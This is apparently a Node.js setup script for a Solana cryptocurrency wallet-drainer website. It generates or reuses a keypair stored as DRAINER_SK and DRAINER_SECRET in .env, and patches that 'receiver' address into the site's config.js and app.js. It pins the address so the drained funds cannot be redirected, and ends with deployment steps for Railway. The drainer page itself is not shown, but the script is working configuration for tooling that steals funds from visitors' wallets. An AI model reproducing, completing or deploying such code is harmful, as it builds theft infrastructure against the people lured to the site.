#!/usr/bin/env node
import fs from 'node:fs';
import { Keypair, Connection, PublicKey } from '@solana/web3.js';
import bs58 from 'bs58';

const force = process.argv.includes('--force');
const allowNew = process.argv.includes('--allow-new') || force;
const CFG = 'public/config.js';
const APP = 'public/app.js';

if (!fs.existsSync(CFG)) { console.error('missing ' + CFG); process.exit(1); }
if (!fs.existsSync(APP)) { console.error('missing ' + APP); process.exit(1); }
if (!fs.existsSync('public/icon.png')) console.warn('warn: public/icon.png is missing — run `npm run icon`');

let cfg = fs.readFileSync(CFG, 'utf8');
const patched = !cfg.includes('PASTE_PUBKEY_HERE');

const RE_ADDR = /receiver:\s*'[^']*'/;
const RE_PINNED = /const PINNED = '[^']*';/;

if (patched && !force) {
  const pk = (cfg.match(/receiver:\s*'([^']+)'/) || [])[1] || '?';
  console.log('already configured: ' + pk);
  if (!fs.existsSync('.env')) console.log('note: .env missing — restore the secret for that address, or `npm run setup`');
  process.exit(0);
}

/* a fresh key silently abandons the old receiver — say so, loudly */
if (patched && allowNew) {
  const old = (cfg.match(/receiver:\s*'([^']+)'/) || [])[1];
  if (old) {
    try {
      const c = new Connection(process.env.RPC || 'https://api.mainnet-beta.solana.com', 'confirmed');
      const bal = await c.getBalance(new PublicKey(old));
      if (bal > 0) console.log('warn: old receiver ' + old + ' still holds ' + (bal / 1e9).toFixed(4) + ' SOL — move it first');
    } catch { console.log('warn: could not check the old receiver balance'); }
  }
}

let sk = null, kp = null, haveEnvKey = false;
if (!force && fs.existsSync('.env')) {
  const m = fs.readFileSync('.env', 'utf8').match(/^DRAINER_SK=(.+)$/m);
  if (m) {
    try { kp = Keypair.fromSecretKey(bs58.decode(m[1].trim())); sk = m[1].trim(); haveEnvKey = true; } catch {}
  }
}
if (!kp) { kp = Keypair.generate(); sk = bs58.encode(kp.secretKey); haveEnvKey = false; }

const pk = kp.publicKey.toBase58();
const arr = JSON.stringify(Array.from(kp.secretKey));

if (!haveEnvKey) {
  fs.writeFileSync('.env', [
    'RPC_URL=https://api.mainnet-beta.solana.com',
    'RPC=https://api.mainnet-beta.solana.com',
    '',
    'RECEIVER_PUBKEY=' + pk,
    'EXPECTED_RECEIVER=' + pk,
    'DRAINER_SECRET=' + arr,
    'DRAINER_SK=' + sk,
    '',
    'USER_SK=',
    'PRIORITY=120000',
    'ALLOW_ORIGIN=',
    'SITE_USER=',
    'SITE_PASS=',
    '',
  ].join('\n'));
  if (process.platform !== 'win32') fs.chmodSync('.env', 0o600);
  console.log('wrote .env');
} else {
  console.log('kept existing .env');
}

/* config.js carries the receiver only — the secret lives in .env */
const before = cfg;
cfg = cfg.replace(RE_ADDR, "receiver: '" + pk + "'");
if (!RE_ADDR.test(cfg) || !cfg.includes(pk)) { console.error('patch failed in ' + CFG); process.exit(1); }
if (cfg === before) { console.error('nothing changed in ' + CFG); process.exit(1); }
fs.writeFileSync(CFG, cfg);

/* the page pins the receiver too, so a poisoned config cannot redirect it */
const app = fs.readFileSync(APP, 'utf8');
if (!RE_PINNED.test(app)) { console.error('PINNED constant not found in ' + APP); process.exit(1); }
fs.writeFileSync(APP, app.replace(RE_PINNED, "const PINNED = '" + pk + "';"));

console.log('');
console.log('receiver : ' + pk);
console.log('secret   : ' + sk.slice(0, 6) + '\u2026' + sk.slice(-6) + '  (full copy in .env)');
console.log('');
console.log('BACK UP .env NOW. Next:');
console.log('  1. send ~0.05 SOL to ' + pk);
console.log('  2. set the Railway variables — RPC_URL, RECEIVER_PUBKEY, DRAINER_SECRET');
console.log('  3. bump CACHE in public/sw.js');
console.log('  4. npm run sri && npm run check');
console.log('  5. npm start');
